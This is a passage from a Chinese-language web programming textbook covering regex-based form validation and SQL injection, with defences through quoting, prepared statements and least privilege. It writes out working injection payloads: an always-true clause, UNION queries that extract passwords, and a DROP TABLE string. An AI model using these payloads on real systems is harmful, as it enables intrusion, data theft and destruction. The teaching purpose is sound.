| + | 至少匹配 1 次出现 | /Go+gle/ |
| * | 至少匹配 0 次出现 | /Hi!*/ |
| ? | 匹配 0 次或 1 次出现 | /Mrs?. Smith/ |
| {min,max} | 匹配 min 到 max 次出现（包含两端）；min 或 max 可以省略，或只能指定一个值 | /L(OL){2,4}/<br>/ (kek){3,}/<br>/hello{1,10}/<br>/Go(2)gle/ |
| [characters] | 字符集（匹配任意一个） | [aeiou] |
| [char-char] | 字符范围（匹配范围内的任意一个字符） | [a-z] |
| [^characters] | 反转字符范围（匹配其他任何内容） | [^0-9] |
| \d, \D | 数字和非数字的字符集 | /-?\d+/ |
| \w, \W | “单词字符”（字母、数字、下划线） | /\w+ \w+/ |
| \s, \S | 空白字符和非空白字符 | /Hi\s*There/ |
| \integer | 对第 N 个带括号组的后向引用 | /(\w+) \1/ |

表 15.2 正则表达式语法参考

## 15.3.4 HTML 中的正则表达式

| 属性 | 值 | 描述 |
| :--- | :--- | :--- |
| maxlength | 整数 | 允许的输入最大长度 |
| novalidate | novalidate | 表示浏览器在提交前不应检查值 |
| pattern | 正则表达式 | 指示哪些输入有效的正则表达式（稍后介绍） |
| required | required | 浏览器是否应在留空时显示错误 |

表 15.3 HTML input 标签用于验证的属性





回顾，大多数 HTML 表单元素由各种类型的 input 标签组成。HTML5 为 input 标签添加了一些属性，以提供对客户端表单验证的有限支持。如前所述，客户端验证作为唯一的验证手段是不可靠的，但它仍然有助于提供更愉快的用户体验。

HTML5 中最简单的验证方式是设置 required 属性，以指示浏览器在该字段值为空白时阻止表单提交。任何非空白值（包括仅一个空格）都将允许表单提交。示例 15.12 演示了这一点。

```
<input type="number" name="zipcode" required="required" />
```

![](img/b9238616310716971170a44e5b96fc70_616_0.png)

### 示例 15.12 HTML5 required 属性

HTML5 还支持将给定表单字段的内容与正则表达式进行检查，并在字段文本与正则表达式匹配之前阻止表单提交。要指示浏览器使用正则表达式验证输入字段，请将 input 标签上的 pattern 属性设置为表示正则表达式的字符串。在此上下文中，我们省略起始和结束斜杠 / 标记，而是使用引号将正则表达式括起来。一般语法如下所示：

```
<input attributes pattern="regex" />
```

### 示例 15.13 输入 pattern 说明符的语法模板

示例 15.14 显示了一个文本框，用户预期在其中输入五位数的邮政编码。我们使用 pattern \d{5} 来指示指定的格式。如果用户不匹配正确格式，默认情况下大多数浏览器会以某种方式突出显示无效字段并显示默认错误消息。如果你想要针对该字段及其格式的更具描述性的错误消息，可以使用 input 标签的 title 属性提供此类消息。

```
<input type="number" name="zipcode" required="required" pattern="\d{5}" title="ZIP codes must be exactly 5 digits" />
```

![](img/b9238616310716971170a44e5b96fc70_616_1.png)

### 示例 15.14 HTML5 pattern 属性

这可以帮助用户直观地看到哪些表单值正确或错误。CSS3 添加了几个有用的伪类，用于表示处于各种有效性状态的表单元素。回顾，伪类以冒号开头，表示元素的状态，例如 :hover 表示鼠标悬停的元素。表 15.4 列出了这些伪类。

| 伪类 | 说明 |
| :--- | :--- |
| :valid | 数据当前有效的控件 |
| :invalid | 数据当前无效或不完整的控件 |
| :required | 已设置 required 属性的控件 |
| :optional | *未*设置 required 属性的控件 |
| :in-range | 数字在合法范围内的数值类型控件 |
| :out-of-range | 数字超出合法范围的数值类型控件 |
| :read-only | 已设置 readonly 属性的控件 |
| :read-write | *未*设置 readonly 属性的控件 |

### 表 15.4 与表单验证相关的 CSS3 伪类

示例 15.15 显示了带有各种应用了验证模式的控件的表单的 HTML 和 CSS 代码。CSS 代码使无效表单字段以红色背景和斜体字体高亮显示，而有效字段则为绿色并使用粗体字体。颜色在本教材的黑白打印示例输出中不显示，但字体样式指示哪些样式已应用于哪个字段。

```
<div><strong>Age:</strong>
<input type="number" name="age" size="8"
required="required" pattern="\d{1,2}" min="1" max="99"
title="Age must be a non-negative integer" />
</div>
<div><strong>State:</strong>
<input type="text" name="state" size="4" maxlength="2" required="required"
pattern="[A-Z]{2}" title="State must be two uppercase letters" />
</div>
<div><strong>ZIP:</strong>
<input type="number" name="zipcode" size="8" required="required"
pattern="\d{5}$" title="ZIP codes must be exactly 5 digits" />
</div>
<div><strong><input type="submit" /></strong></div>
:valid {
background-color: #99ff99;
font-weight: bold;
}
:invalid {
background-color: #ffbbaa;
font-style: italic;
}
```

![](img/b9238616310716971170a44e5b96fc70_618_0.png)

### 示例 15.15 使用 CSS3 表单验证伪类

如前所述多次，使用这些新的 HTML5 和 CSS3 功能进行表单验证，仅仅是在将表单提交到服务器之前进行初步的薄层有效性检查。这些检查并不能严格强制提交有效数据，因为攻击者在提交前可以轻松修改页面。为解决该问题，我们必须研究 Web 服务器如何在 PHP 中利用正则表达式进行验证。

## 15.3.5 PHP 中的正则表达式

PHP 拥有一组内置函数，使用正则表达式来搜索和操作字符串。PHP 将正则表达式表示为以 “/” 开头和结尾的字符串。表 15.5 列出了这些函数。许多接受字符串作为主体的函数也可以接受数组；在这种情况下，函数将自身应用于数组的每个元素并返回结果数组。

| 函数 | 说明 |
| :--- | :--- |
| preg_match(regex, string) | 返回给定正则表达式模式在给定字符串中出现的次数 |
| preg_replace(regex, replacement, string) | 返回一个新字符串，其中给定正则表达式的所有出现都被给定文本替换 |
| preg_split(regex, string) | 返回给定字符串的部分数组，使用正则表达式作为分隔符进行拆分 |
| preg_quote(string, delimiter) | 返回给定字符串的转义版本，适合在正则表达式中使用 |
| preg_filter, preg_grep, preg_last_error, preg_match_all, preg_replace_callback | 其他函数（请参阅在线文档） |

### 表 15.5 PHP 正则表达式函数

示例 15.16 演示了使用其中几个函数的简短示例。正则表达式的语法符合我们的预期，模式表示为形式为 “/pattern/” 的字符串。请注意，函数返回其结果，因此如果你试图修改给定字符串，必须将返回的值重新赋给你的变量。还请注意，由于反斜杠 \\ 已经是 PHP 字符串中的转义字符，要表示正则表达式意义上的反斜杠，我们实际上必须写两个反斜杠 \\\\。

```
# replace vowels with stars, case insensitively
$str = "the quick brown fox";
$str = preg_replace("/[aeiou]/i", "*", $str); # th* q*ck br*wn f*x

# break apart into words
$words = preg_split("/[ ]+/", $str); # ("th*", "q*ck", "br*wn", "f*x")

# capitalize words that had 2+ consecutive vowels
for ($i = 0; $i < count($words); $i++) {
    if (preg_match("/^[^ ]{2,}/", $words[$i])) {
        $words[$i] = strtoupper($words[$i]); # ("TH*", "Q*CK", "br*wn", "f*x")
    }
}
```

### 示例 15.16 使用 PHP 正则表达式函数

正则表达式函数更常见且更实用的用途是验证。示例 15.17 展示了使用这些函数验证通过 $_GET 或 $_POST 超全局数组传递的查询参数的演示。

```
# validate 5-digit postal ZIP codes
$zip = $_POST["zip"];
if (!preg_match("/^\d{5}$/", $zip)) {
    print "Error, invalid ZIP code.";
}
```

```
# validate 16-digit credit card numbers (optional dashes every 4 numbers)
$creditcard = $_POST["creditcard"];
if (!preg_match("/^\d{4}-?\d{4}-?\d{4}-?\d{4}$/", $creditcard)) {
    print "Error, invalid credit card number.";
}
```

```
# strip non-letters out of name
$first_name = $_POST["firstname"];
$first_name = preg_replace("/[^a-zA-Z]+", "", $first_name);
...
```

### 示例 15.17 使用 PHP 正则表达式函数进行输入验证

我们不会深入探讨使用这些函数的更多细节，因为使用它们最困难的部分是获得正确的正则表达式，这更多是一个正则表达式问题，而不是 PHP 问题。函数本身大多简单直接且有用。

即使具备基本的正则表达式知识，要创建一个完美的正则表达式以仔细排除所有无效输入同时允许所有有效输入，也可能很棘手。出于这个原因，PHP 和其他语言中存在许多外部库来帮助输入验证。此类库超出了本教材的范围，但如果你感兴趣，PHP 中用于验证和其他功能的一些有用库和框架包括 Zend、Codeigniter、CakePHP 和 Symfony。如果你需要企业级输入验证，并且不想信任自己为电子邮件地址、密码或信用卡号码创建完美的正则表达式，请考虑使用其中一个库。





## 15.3.6 JavaScript 中的正则表达式

与 PHP 类似，JavaScript 内置了对正则表达式的支持。从某种意义上说，JavaScript 的支持甚至比 PHP 更好，因为正则表达式实际上是 JavaScript 中的内置数据类型。与 PHP 中函数将正则表达式和要处理的字符串作为参数不同，JavaScript 采用更面向对象的方法，其中各种对象包含期望传入正则表达式的方法。

借助新的 HTML5 表单验证正则表达式功能，大多数表单验证不再需要 JavaScript 中的正则表达式。但它们仍然是语言中有用的一部分，可用于执行比 HTML5 pattern 属性所能实现的更复杂的检查逻辑。此外，新的 HTML5 功能并非在所有浏览器中都得到普遍支持，而 JavaScript 的正则表达式功能是语言的核心部分，即使在旧版浏览器中也得到良好支持。

在 JavaScript 中使用正则表达式最基本的方法是调用接受正则表达式作为参数的字符串对象方法。表 15.6 列出了这些方法。例如，match 方法接受一个正则表达式作为参数，并返回字符串是否符合正则表达式描述的模式。从技术上讲，该方法将匹配项本身作为字符串数组返回，如果没有此类匹配项则返回 null。不过，如果你只想查看字符串是否符合模式，则不需要查看数组。你可以直接检查函数的结果是否为“真值”，方法是将函数调用本身用作 if 语句中的测试：

```
if (string.match(/pattern/)) {
    statements;
}
```

| 方法 | 描述 |
| :--- | :--- |
| string.match(regex) | 返回一个数组，包含在给定字符串中找到给定正则表达式模式的位置，如果未找到匹配项则返回 null |
| string.replace(regex, replacement) | 返回一个新字符串，其中给定正则表达式的部分/全部出现被给定文本替换 |

表 15.6 JavaScript 字符串正则表达式方法

JavaScript 正则表达式与 PHP 的一个重要区别在于，默认情况下它们只替换模式的单个出现。如果要在字符串中全局替换模式，必须在正则表达式的结束 / 后放置 g 标志。示例 15.18 演示了如何使用一些字符串方法来操作页面上文本框中的文本。

```
// suppose that the user has typed "Marty Stepp" into the "name" text box
var str = document.getElementById("username").value;
if (str.match(/Marty/)) {
    str = str.replace(/[a-z]/, "x"); // "Mxrty Stepp"
    str = str.replace(/[a-z]/g, "x"); // "Mxxx x Sxxx"
    str = str.replace(/[^A-Z]+/g, ""); // "MS"
}
...
```

示例 15.18 使用 JavaScript 正则表达式字符串方法

你可以将正则表达式存储在变量中，并像操作任何其他对象一样操作它，如示例 15.19 所示。

```
var regex = /[A-Z]+/;
var str = "hello there";
if (str.match(regex)) {
    alert("Non-letter detected!");
}
```

## 示例 15.19 存储为变量的正则表达式

JavaScript 中的正则表达式实际上是一种称为 RegExp 的类型的对象。你可以在代码中使用 RegExp 构造函数创建 RegExp 类型的对象，其参数为表示正则表达式模式的字符串和表示任何标志（如 g（全局）或 i（不区分大小写））的另一个字符串。/pattern/ 语法是创建 RegExp 对象的简写形式。

```
var name = new RegExp(pattern, modifiers);
```

通常你不需要显式使用构造函数构造正则表达式 RegExp；唯一可能需要这样做的情况是，如果你在运行时代码中有一个字符串，想将其用作正则表达式。RegExp 对象可以传递给前面所示的字符串方法 match 和 replace，或者对于匹配，你可以改为调用 RegExp 自身的 test 或 exec 方法，这些方法接受字符串作为参数并返回关于字符串是否匹配表达式的信息。请注意，与 PHP 一样，当你的正则表达式是字符串并且想在正则表达式中包含反斜杠 \ 时，必须实际写两个反斜杠 \\。

```
var dollars = "$[0-9]+\\.[0-9]{2}";
var regex = new RegExp(dollars, "g");
if (regex.test("$123.45")) { ... }
```

## 最后的想法

客户端验证很容易被绕过，但这并不意味着你不应该使用它。大多数用户会感激你在提交前通知他们提供了无效数据，因为这省去了他们返回并重新填写表单的麻烦。然而，它不应该是你唯一的防线。在服务器端代码中，始终进行双重检查。永远不要假设用户提供给你的数据已经通过了页面的客户端验证检查和模式，因为用户很容易修改页面并违反这一假设。不要假设任何事情；不信任任何人。

## 自我检查

- 11. 隐式验证和显式验证有什么区别？各举一例。
- 12. 客户端验证和服务器端验证有什么区别？哪一种更好或更差，如果有，为什么？
- 13. 攻击者绕过客户端验证的两种方式是什么？
- 14. 正则表达式如何帮助输入验证过程？
- 15. 哪个正则表达式匹配 DNA（A、C、G 或 T 组成的字符串）？
- 16. 哪个正则表达式匹配字母等级，如 A、B+ 或 D-？
- 17. 哪个正则表达式匹配至少为 $100.00 的金额？

## 15.4 SQL 注入

在前面的章节中，我们编写了获取用户输入并在构建 SQL 查询时使用它的应用程序。这样做时，很容易犯下信任用户输入的错误，从而导致所谓的 SQL 注入漏洞。SQL 注入是指将恶意 SQL 数据库查询插入网站，以泄露敏感数据库数据或对数据进行不需要的修改。SQL 注入是代码注入的另一个示例，类似于本章前面讨论的跨站点脚本攻击。区别在于，SQL 注入不是将 HTML 或 JavaScript 内容插入页面，而是攻击者试图将任意或恶意 SQL 命令插入到我们网站正在执行的数据库查询中。

> SQL 注入
> 将恶意内容插入 SQL 查询以暴露或损坏数据库数据。

SQL 注入攻击每天都在影响真实网站，导致数据损坏、数据丢失/销毁以及私人数据被公开。这是一个真实的威胁，避免此类攻击是编写安全 Web 应用程序的极其重要的一部分。由于数据泄露或损坏对攻击者来说可能非常有价值，一些研究表明，许多网站报告称它们平均每小时收到 71 次 SQL 注入攻击尝试。一些最受欢迎的网站每小时收到高达 1000 次尝试。具有讽刺意味的是，MySQL 的网站 mysql.com 于 2011 年 3 月 27 日遭到 SQL 注入攻击而被攻破。

### 15.4.1 典型的 SQL 注入攻击

SQL 注入最好通过示例来解释。考虑示例 15.20 中的 PHP 代码：该查询检索标题与用户提交的 name 查询参数匹配的电影的年份。

```
$db = new PDO("mysql:dbname=imdb_small", "jessica", "guinness");
$rows = $db->query("SELECT year FROM movies
WHERE name='" . $_GET["name"] . "'");
```

示例 15.20 使用未转义输入的 PHP SQL 查询

问问自己：这段代码做了什么假设？它可能会受到什么攻击？考虑用户将以下内容作为电影标题发送的情况：

Hitchhiker's Guide to the Galaxy, The

这会导致查询变为示例 15.21 所示的文本。运行时，此查询会导致错误。电影标题中的撇号导致字符串在单词 "Hitchhiker" 后关闭，因此 MySQL 将标题的其余部分解释为整体查询的一部分。由于 "Guide to the Galaxy, The" 不是有效的 SQL 语法，最终结果是我们的 PHP 代码将抛出异常并向用户显示错误消息。

> "SELECT year FROM movies WHERE name='Hitchhiker's Guide to the Galaxy, The.'"

示例 15.21 无效查询（语法错误）

让用户看到错误消息可能看起来不太有害，但它确实说明了我们代码中的一个重要问题。无论用户作为电影标题输入什么，都会直接注入到我们的查询中并作为查询的一部分进行解释，即使用户输入包含 ' 等属于 SQL 语法的字符！允许用户将任意内容注入 SQL 查询非常危险，正如我们即将发现的那样。

> 安全提示
> 绝不要将用户输入直接注入 SQL 查询。





## 暴露数据

让我们像攻击者一样思考。无论我们将什么作为电影名称输入，都会直接粘贴到查询的那部分中。我们不仅可以使用一个 ' 单引号来结束正在插入的名称字符串，还可以添加其他 SQL 语法来调整查询匹配哪些行。假设我们提供以下奇怪的输入。请注意开头的 ' 单引号以及结尾处缺少单引号。

```
' OR '1'='1
```

生成的查询如示例 15.22 所示。此查询的 WHERE 子句现在对每一行都为真，因此会导致页面上显示每部电影。因此，生成的网页现在可能会在屏幕上列出数据库中的每一部电影。哎呀。

```
"SELECT year FROM movies WHERE name='' OR '1'='1'"
```

## 示例 15.22 匹配所有行的不当查询

如果我们的数据只是电影信息，暴露表数据可能不会造成很大损害。但假设我们的网站还有一个名为 users 的表，用于管理包含密码和信用卡号码或其他敏感信息的用户账户。列出整个数据库表造成的损害可能非常巨大。幸运的是，此示例不查询 users 表，因此该数据是安全的。真的吗？

SQL 注入的威力允许我们修改查询，超出其原本打算影响的表。首先，我们需要了解一个新的 SQL 运算符：UNION。二元运算符 UNION 可以放置在两个返回相同列数的 SQL 查询之间。它的功能是将第一个查询的结果集与第二个查询的结果集连接起来，生成合并结果。其一般语法如示例 15.23 所示。

```
first SQL query UNION second SQL query
```

## 示例 15.23 SQL UNION 语句的语法模板

UNION 的演示如示例 15.24 所示。该示例只是一个非常简单的用法，它将两个各返回一部电影的查询连接成一个显示两部电影的结果。

```
mysql> SELECT name, year
-> FROM movies
-> WHERE name = 'Hitchhiker\'s Guide to the Galaxy, The'
-> UNION
-> SELECT name, year
-> FROM movies
-> WHERE name = 'Monty Python and the Holy Grail';
```

| 名称 | 年份 |
| :--- | :--- |
| 银河系搭车客指南 | 2005 |
| 蒙蒂·派森与圣杯 | 1975 |

2 行记录 (0.00 秒)

## 示例 15.24 SQL UNION 查询

作为攻击者，我们如何利用 SQL UNION 功能？假设我们希望管理员能够登录并编辑电影信息，因此数据库还包含一个 users 表，其中包含 username 和 password 字段。鉴于此，请考虑以下输入：

```
' UNION SELECT password FROM users WHERE username='admin
```

生成的总体查询如示例 15.25 所示。显示给攻击者浏览器的生成页面将包含管理员的密码。

```
"SELECT year FROM movies WHERE name='' UNION SELECT password FROM users WHERE username='admin'"
```

## 示例 15.25 使用 UNION 暴露用户密码的查询

因为我们的 PHP 代码假设用户输入中没有单引号，所以我们易受会泄露用户密码的攻击。这是一个大问题。

## 修改或销毁数据

精明的攻击者可以做比列出数据更糟糕的事情。具体来说，攻击者可以随意更改数据。有用于修改行和表的 SQL 语句，例如 UPDATE、INSERT、ALTER TABLE 和 DROP TABLE。一个简单而恶意的做法是删除我们网站的所有数据。以下输入正好做到了这一点：

```
'; DROP TABLE movies; --
```

此输入生成的代码如示例 15.26 所示。查询包含一个分号来终止初始 SELECT 查询，然后有一个单独的 DROP TABLE 查询，指示数据库完全从数据库中删除 movies 表。输入末尾的一对连字符 -- 是 SQL 开始注释的语法。注释的存在是为了确保查询末尾可能存在的任何剩余 SQL 都会被注释掉。这有助于攻击者确保插入的输入在执行查询时不会导致任何语法错误。

```
$rows = $db->query("SELECT year FROM movies WHERE name=''; DROP TABLE movies; --");
```

## 示例 15.26 删除数据库表的恶意查询

怀疑论者可能会说，攻击者在制作这些示例时不会知道我们所知道的一些事情。攻击者可能无法访问我们的 PHP 代码，那么攻击者如何知道我们的数据库表名，例如 users 或 movies？攻击者会知道管理员账户的用户名是 admin 吗？在实践中，这并不重要。攻击者可以尝试许多名称和 ID 的组合，直到发现一个有效的组合。由于攻击者通常运行特殊软件来辅助他们，尝试许多组合通常是自动化的，并且执行起来花费的时间很少。重命名表或账户不足以防范决心坚定的攻击者。

## 15.4.2 防御 SQL 注入

要了解如何保护网站免受 SQL 注入攻击，让我们看一个更具体的示例。在冒险推荐器案例研究中，我们构建了一个应用程序，根据用户的内容和语言偏好推荐要访问的国家。不幸的是，此应用程序的代码易受 SQL 注入攻击。让我们找到、利用，然后修复此漏洞。

## 冒险推荐器中的漏洞

查看此代码中使用的每个 SQL 查询，并确定哪些直接包含用户输入。这样的一个查询如示例 15.27 所示。此代码接受两个用户输入：一个名为 languages 的语言列表和一个名为 continent 的大洲名称。两者都直接传递到查询中，两者都可能被用于攻击。

```
$languages = "'" . implode("', '", $_POST["languages"]) . "'";
$countries_query = "SELECT DISTINCT c.name
FROM countries c
JOIN languages l ON c.code = l.country_code
WHERE c.continent = '" . $_POST["continent"] . "'
AND l.language IN ($languages)
AND l.official = 'T'
AND ((c.gnp * 1000000) / c.population) < 10000
OR c.life_expectancy < 70)
ORDER BY c.name";
$rows = perform_query($countries_query);
```

## 示例 15.27 包含用户输入的 SQL 查询

让我们为 continent 参数设计一个输入，导致页面泄露私密信息。假设同一数据库中有一个名为 users 的表，包含 username 和 password 列，我们想使用 SQL 注入从该表中提取所有用户名和密码。然后，我们可以对 $_POST["continent"] 使用以下输入（为可读性插入了换行符，但实际传递的值中不需要存在）。

```
UNION SELECT CONCAT(username, ' ', password) FROM users
UNION SELECT DISTINCT c.name
FROM Countries c
JOIN CountriesLanguages cl ON c.code = cl.country_code
WHERE c.continent = '
```

该攻击利用了名为 CONCAT 的 SQL 运算符，该运算符连接字符串。我们使用它将用户名和密码合并为单个列，以便我们可以正确地将两个查询合并在一起（它们需要具有相同数量的列）。

此输入插入到原始查询中后，会生成示例 15.28 中所示的查询。插入的 SQL 命令做三件事：完成已指定的查询部分，使其处于可以添加另一个查询的状态；添加 UNION SELECT 以访问私密数据；以及添加另一个 UNION SELECT，使查询处于原始查询末尾仍然是有效 SQL 的状态。当提交此输入时，我们会得到一个显示用户名和密码的页面。

```
SELECT DISTINCT c.name
FROM Countries c
JOIN CountriesLanguages cl ON c.code = cl.country_code
WHERE c.continent = ''
UNION SELECT CONCAT(username, ' ', password) FROM users
UNION SELECT DISTINCT c.name
FROM Countries c
JOIN CountriesLanguages cl ON c.code = cl.country_code
WHERE c.continent = '
AND cl.language IN ("languages")
AND ((c.gnp * 1000000) / c.population) < 10000
OR c.life_expectancy < 70)
ORDER BY name
```



## 符合您下一次冒险偏好的国家有：

- kevin twomeythree@kidoo
- mary password

### 示例 15.28 恶意 SQL 查询，泄露数据

## 清理用户输入

| PDO 方法 | 描述 |
| :--- | :--- |
| query($sql) | 查询数据库（SELECT）并返回匹配的行 |
| exec($sql) | 修改数据库（例如 UPDATE）并返回匹配的行数 |
| quote(str) | 转义字符串中的字符，以便在 SQL 查询中使用 |
| prepare($sql) | 生成 SQL 预处理语句 |

### 表 15.7 PHP PDO 对象方法

幸运的是，我们冒险推荐器中漏洞的解决方案非常简单：绝不要将用户输入直接放入 SQL 语句中。实现此目标有多种方法。我们将首先探讨最简单的方法，即对用户输入进行编码或清理。

将用户提供的字符串插入到我们的 SQL 查询中的主要问题是，它们可能包含诸如 ' 和 -- 之类会影响查询的字符。我们可以编写代码来扫描用户输入并删除任何此类字符。然而，由于我们可能不了解所有 SQL 语法，因此可能不知道所有具有滥用潜力的可能字符。这项工作最好交给专家。

像 PHP 的 PDO 库这样的数据库库通常包含某种函数，可对给定字符串进行编码或加引号，使其可以安全地包含在 SQL 查询中。此类函数会删除或使用反斜杠转义传递给它的字符串中的任何不安全字符。每个要插入到 SQL 查询中的不受信任的值都应首先传递给此类编码函数。

在 PDO 中，执行此任务的函数是 PDO 对象的 quote 方法，它接受一个字符串作为参数，并返回该字符串的安全 SQL 加引号版本。在我们的情况中，重要的是，它会转义撇号，以防止用户跳出我们从用户输入构建的 SQL 字符串。它还会用引号括起来您的参数值，除非您另有指定。例如，$db->quote("'oh no', 'quotes'!") 返回 "'oh no', 'quotes'!"。

示例 15.29 显示了执行查询的代码的修正版本。此版本不易受到 SQL 注入攻击，如果向其传递恶意输入，则不会显示用户数据。

```
$db = new PDO("mysql:dbname=imdb_small", "jessica", "guinness");
...
$languages = array();
foreach ($_POST["languages"] as $language) {
    $languages[] = $db->quote($language);
}
$languages = implode(", ", $languages);
$continent = $db->quote($_POST["continent"]);
$countries_query = "SELECT DISTINCT c.name"
FROM countries c
JOIN languages l ON c.code = l.country_code
WHERE c.continent = $continent
AND l.language IN ($languages)
AND l.official = 'T'
AND ((c.gnp * 1000000) / c.population) < 10000
OR c.life_expectancy < 70)
ORDER BY c.name";
$rows = perform_query($countries_query);
```

### 示例 15.29 带有转义用户输入的 SQL 查询

如果您的应用使用 MySQL 特定的数据库函数（如 mysql_connect 和 mysql_query）而不是 PDO，则应改为查找 mysql_real_escape_string 函数，它与 PDO 对象的 quote 方法基本相同。但我们强烈推荐使用 PDO 而非此类函数，原因在数据库章节中有说明。

在数据库查询中清理用户输入的重要性是一则著名网络漫画《xkcd》的笑点，该漫画名为“Exploits of a Mom”。该漫画描绘了一位母亲接听她儿子学校管理员的电话。管理员很不高兴，因为儿子利用 SQL 注入漏洞攻击了学校的数据库并删除了他们的学生数据。这位母亲并没有对儿子生气或道歉，而是责备管理员未能清理学校的数据库输入。相关漫画可在 http://xkcd.com/327/ 找到。

## 预处理语句

在 PHP 代码中，要确保在将每一段用户输入插入 SQL 查询之前都完美地完成了清理工作，这非常困难。这种技术通常被认为容易出错，并且可能存在错误和漏洞，为 SQL 注入攻击留下可乘之机。

**预处理语句**
一个预编译的 SQL 查询模板，可以填充参数值并多次执行。

创建强健查询的更可靠技术是使用所谓的预处理语句。要理解预处理语句，有助于花点时间思考 MySQL 等数据库服务器应用程序的运作方式。通常，当它收到 SQL 格式的查询时，必须解析该查询以理解其含义。完成此操作后，服务器通常会尝试优化查询，以便尽可能高效地执行。此时，查询被认为已“编译”并准备执行，因此服务器执行查询并返回结果。如果您再次提交相同的查询，则必须重复整个过程，即解析、优化、编译和执行查询。

预处理语句是指您将（大部分或完全）完整的 SQL 查询提交给数据库服务器，并让服务器在实际执行之前提前执行解析、优化和编译查询的步骤。这样做有几个好处。首先，它更高效；查询只需编译一次，之后就可以快速执行多次。

预处理语句的另一个重要好处是，它允许您“锁定”查询的结构，使其无法被恶意用户输入篡改。您提供查询的完整文本，并在将插入用户输入的位置留下标记。数据库服务器会构建整个查询以供执行，并为这些特定输入值留出空白位置。其理念是，即使您后来尝试插入一长段输入（例如 SQL 语法和 UNION 语句），预处理语句也已经编译并锁定了其查询结构，不会向自身添加更多大型语句（例如 UNION），只接受简单值。

通过示例，这一概念会更加清晰。在使用 PDO 库的 PHP 中，预处理语句是使用 PDO 对象的 prepare 方法创建的。该方法接受一个表示完整或部分查询的字符串参数，并返回 PDOStatement 类型的对象。此语句对象具有自己的方法，可让您使用最初准备的查询中任何缺失参数的给定值来执行它。

其理念是，在任何原本会插入用户输入的地方，您都应该改为放置特殊参数标记。指定参数标记的一种方法是使用问号，?。

```
$stmt = $db->prepare("SELECT * FROM user WHERE name=? AND password=?");
```

调用 prepare 方法并不会实际运行查询；它只是预编译预处理语句。要实际运行查询，请在 PDOStatement 对象上调用 execute 方法。execute 方法接受一个数组，您在其中传入要替换问号标记的值。在下面的示例中，我们为第一个参数（名称）提供 "kevin"，为第二个参数标记（密码）提供 "twentythreeskidoo"。

```
$stmt->execute(array("kevin", "twentythreeskidoo"));
```

更可能的是，数组中的值来自用户输入；这正是重点所在。因此，查询执行会更像这样：

```
$stmt->execute(array($_POST["name"], $_POST["pw"]));
```

指定参数标记的另一种方法是使用冒号开头的名称。名称可以是您选择的任何标识符。

```
$stmt = $db->prepare("SELECT * FROM user WHERE name=:name AND password=:pw");
```

执行查询时，您现在传递一个关联数组，包含 "name" => "value" 键值对。

```
$stmt->execute(array(":name" => $_POST["name"], ":pw" => $_POST["pw"]));
```

这种风格与问号风格的行为相同，但它更明确地指明哪个值映射到哪个参数标记。我们推荐这种第二种风格，因为它不太可能错误地为错误的参数传递错误的值。

另一种风格是在调用 execute 之前，通过在 PDOStatement 对象上调用 bindParam 方法来单独绑定每个参数的值。该方法接受两个参数：参数标记名称和要绑定到该参数的值。如果您以这种方式逐个绑定参数，则在调用 execute 时无需传递任何内容。

```
$stmt->bindParam(":name", $_POST["name"]);
$stmt->bindParam(":pw", $_POST["pw"]);
$stmt->execute();
```

您可以传递一个可选的第三个参数，即表示要使用的数据类型的常量。类型常量有助于 PDO 知道是否要在参数值周围加上引号或其他标记（例如，如果它是字符串）。常见类型包括用于字符串（默认）的 PDO::PARAM_STR 或用于整数的 PDO::PARAM_INT。如果您不提供类型，数据库服务器会尽力从数据库的表列类型推断类型。





无论如何，所有参数标记都必须绑定到值，查询才能执行。如果你尝试在未为所有标记提供值的情况下执行预处理语句，将会发生错误。

示例 15.30 展示了一段完整的代码片段，用于通过 PDO 连接数据库并创建和执行预处理语句。该代码搜索用户提供的年份期间制作的所有电影。该代码免受 SQL 注入攻击，因为无论用户为年份提供什么值，它都会被正确转义并插入到编译后的语句中，因此无法添加新的 SQL 语法来干扰查询。

```
<?php
$db = new PDO("mysql:dbname=imdb_small", "jessica", "guinness");
$db->setAttribute(PDO::ATTR_ERRMODE, PDO::ERRMODE_EXCEPTION);
$stmt = $db->prepare("SELECT * FROM movies WHERE year = :year");
$stmt->execute(array(":year" => $_GET["year"]));
?>
```

```
<h1>Movies Made in <?= $_GET["year"] ?>?</h1>
<ul>
<?php foreach ($stmt as $row) { ?>
<li><?= htmlspecialchars($row["name"]) ?> got a score of
<?= htmlspecialchars($row["rank"]) ?> </li>
<?php } ?>
</ul>
```

### 示例 15.30 执行 PDO 预处理语句

表 15.8 列出了 PDOStatement 对象的方法。其中许多在本教材展示的示例中并不需要，但为了完整性，这里列出了它们。

| PDOStatement 方法 | 描述 |
|---|---|
| bindColumn, bindParam, bindValue | 为参数标记提供值 |
| errorCode, errorInfo | 关于最近 SQL 错误的信息 |
| execute | 运行查询；成功时返回 TRUE，失败时返回 FALSE |
| fetch, fetchAll, fetchColumn | 执行后返回查询的结果行 |
| getAttribute, setAttribute | 查询的各种设置和选项 |
| rowCount | 返回查询影响的行数 |

### 表 15.8 PDOStatement 对象方法

从表面上看，预处理语句的语法和理念可能看起来像普通的数据库查询；查询的大部分只是固定字符串，但部分内容来自用户输入参数的动态输入。关键在于，当你不使用预处理语句时，你插入的用户输入参数可以是任何东西，包括整个查询、UNION 或复杂的 SQL 语法；但当你使用预处理语句时，查询已经编译成一种格式，它只允许插入简单的值（如整数或字符串）来完成查询的一个小子句。因此，它对畸形输入和 SQL 注入是安全的。

## 限制数据库权限

前面的所有示例都依赖于一个共同事实：用于访问数据库的 MySQL 用户账户拥有足够的权限来访问数据库中每个表（如 users 表）的数据，并拥有从表中删除数据的足够权限。但并非必须如此。防御 SQL 注入攻击的另一种强大武器，就是简单地将相关 MySQL 用户设置为无法执行那些操作。这样，即使恶意查询不知怎地溜过去了，数据库也会拒绝执行该查询。这是最小权限原则的一个示例，该原则指出，任何操作都应在具有执行该操作所需最小权限集的用户上下文中执行。

本教材未讨论 MySQL 中用户账户的创建和管理，但 MySQL 中有几个命令用于设置用户权限。此类语法的完整讨论超出了本教材的范围；请查阅 MySQL 在线文档以了解更多信息。但我们将给出一个简短示例来说明该概念。

限制特定数据库或表上用户权限的最基本方法是使用 SQL DENY 语句；其一般语法如示例 15.31 所示。权限通常是你想要禁止的查询类型名称，例如 SELECT 或 INSERT 或 DELETE，或者你可以使用 * 表示所有权限。ON 部分指定要影响的表，或者你可以使用 database.* 指定数据库中的所有表。

```
DENY privilege ON database.table TO username;
```

### 示例 15.31 SQL DENY 语句

